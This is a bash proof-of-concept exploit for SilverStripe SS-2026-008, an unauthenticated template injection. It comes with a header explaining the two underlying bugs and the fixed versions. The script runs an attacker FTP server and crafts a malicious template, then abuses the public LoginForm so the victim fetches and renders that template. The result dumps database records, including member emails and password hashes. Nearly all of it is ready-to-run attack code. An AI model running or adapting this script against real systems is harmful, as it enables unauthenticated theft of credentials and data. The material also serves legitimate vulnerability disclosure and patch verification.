#!/usr/bin/env bash
#
# ss2026008_poc.sh
#
# SilverStripe SS-2026-008 — Unauthenticated template injection via form submission.
# This PoC demonstrates the *data-disclosure* impact: an unauthenticated attacker
# coerces the LoginForm into rendering an attacker-hosted template, and uses the
# built-in `$List('<class>')` template global to read arbitrary DataObject tables
# straight out of the database (e.g. the Member table + password hashes).
#
# Root cause (two bugs, both required):
#   1. silverstripe/framework  <= 6.3.9  (FormRequestHandler::httpSubmission)
#        Any public method on a Form is callable via an `action_<name>` field with
#        NO checkAccessAction() check -> we can call Form::setTemplate() unauth.
#   2. silverstripe/template-engine <= 1.0.2  (SSTemplateEngine::findTemplate)
#        A ".ss" template path is accepted on file_exists() alone, with no scheme
#        check -> the path can be a stream wrapper (ftp://, etc.), so the server
#        fetches and renders an ATTACKER-controlled template.
#
# Fixed in: silverstripe/framework 6.3.10 / silverstripe/template-engine 1.0.3
#           (SS-2026-008; framework PR #12077, template-engine 72915544).
#
# >>> Authorized security testing / research use only. <<<
#
# Requirements: bash, curl, python3 + pyftpdlib  (pip install pyftpdlib)
#
# Usage:
#   ./ss2026008_poc.sh
#   TARGET=http://victim:8080 LISTEN_HOST=10.0.0.5 ./ss2026008_poc.sh
#   DATACLASS='SilverStripe\Security\Member' ./ss2026008_poc.sh
#
set -euo pipefail

# ---- configuration (override via environment) -------------------------------
TARGET="${TARGET:-http://127.0.0.1:8081}"              # victim SilverStripe base URL
FORM_PATH="${FORM_PATH:-/Security/login/default/LoginForm}"  # a public Form's handler URL
LISTEN_HOST="${LISTEN_HOST:-host.docker.internal}"     # how the VICTIM reaches our FTP (callback)
BIND_ADDR="${BIND_ADDR:-0.0.0.0}"                      # local bind address for our FTP
FTP_PORT="${FTP_PORT:-2121}"
DATACLASS="${DATACLASS:-SilverStripe\\Security\\Member}"  # DataObject class to dump
# Template fields to pull from each record (SilverStripe template syntax):
ROW_FIELDS="${ROW_FIELDS:-ID=\$ID;Email=\$Email;FirstName=\$FirstName;Surname=\$Surname;PasswordHash=\$Password}"

WORKDIR="$(mktemp -d)"
PAYLOAD="${WORKDIR}/poc.ss"
JAR="${WORKDIR}/cookies.txt"
FTP_PID=""

cleanup() {
  [ -n "${FTP_PID}" ] && kill "${FTP_PID}" 2>/dev/null || true
  rm -rf "${WORKDIR}"
}
trap cleanup EXIT

say(){ printf '\033[1;34m[*]\033[0m %s\n' "$*"; }
ok(){  printf '\033[1;32m[+]\033[0m %s\n' "$*"; }
err(){ printf '\033[1;31m[!]\033[0m %s\n' "$*" >&2; }

# ---- 0. sanity --------------------------------------------------------------
command -v curl   >/dev/null || { err "curl is required";   exit 1; }
command -v python3>/dev/null || { err "python3 is required";exit 1; }
python3 -c 'import pyftpdlib' 2>/dev/null || { err "pyftpdlib missing: pip install pyftpdlib"; exit 1; }

# ---- 1. build the malicious template ----------------------------------------
# $List('<class>') -> DataList::create('<class>') with no class restriction.
cat > "${PAYLOAD}" <<EOF
===SS2026008_POC_START===
<% loop \$List('${DATACLASS}') %>ROW|${ROW_FIELDS}<% end_loop %>
===SS2026008_POC_END===
EOF
say "Payload template (${DATACLASS}):"
sed 's/^/      /' "${PAYLOAD}"

# ---- 2. start the attacker FTP server (anonymous, read-only) ----------------
say "Starting attacker FTP on ${BIND_ADDR}:${FTP_PORT} serving ${WORKDIR}"
python3 -m pyftpdlib -i "${BIND_ADDR}" -p "${FTP_PORT}" -d "${WORKDIR}" >/dev/null 2>&1 &
FTP_PID=$!
sleep 1
kill -0 "${FTP_PID}" 2>/dev/null || { err "FTP server failed to start (port in use?)"; exit 1; }

# ---- 3. grab a CSRF SecurityID from the public login page -------------------
say "Fetching ${TARGET}/Security/login for a SecurityID (unauthenticated)"
LOGIN_HTML="$(curl -s -c "${JAR}" "${TARGET}/Security/login")"
SID="$(printf '%s' "${LOGIN_HTML}" | grep -oE 'name="SecurityID"[^>]*value="[^"]+"' | grep -oE 'value="[^"]+"' | head -1 | cut -d'"' -f2)"
[ -n "${SID}" ] && ok "SecurityID=${SID}" || { err "could not extract SecurityID"; exit 1; }

# ---- 4. fire SS-2026-008: unauth setTemplate -> remote ftp template ---------
FTP_URL="ftp://${LISTEN_HOST}:${FTP_PORT}/poc.ss"
say "Submitting exploit -> T=${FTP_URL}"
RESP="$(curl -s -b "${JAR}" \
  --data-urlencode "Email=poc@example.com" \
  --data-urlencode "Password=poc" \
  --data-urlencode "SecurityID=${SID}" \
  --data-urlencode "action_setTemplate=1" \
  --data-urlencode "T=${FTP_URL}" \
  "${TARGET}${FORM_PATH}/httpSubmission/forTemplate")"

# ---- 5. extract the dumped rows ---------------------------------------------
if printf '%s' "${RESP}" | grep -q 'SS2026008_POC_START'; then
  ok "Database records returned by the victim:"
  printf '%s\n' "${RESP}" | grep -oE 'ROW\|[^<]*' | sed 's/^ROW|/      /'
  echo
  ok "SS-2026-008 unauthenticated DB read confirmed for class: ${DATACLASS}"
else
  err "No marker in response — target may be patched (framework >=6.3.10 / template-engine >=1.0.3),"
  err "or the remote-template delivery was rejected. First 300 bytes of response:"
  printf '%s' "${RESP}" | head -c 300; echo
  exit 2
fi
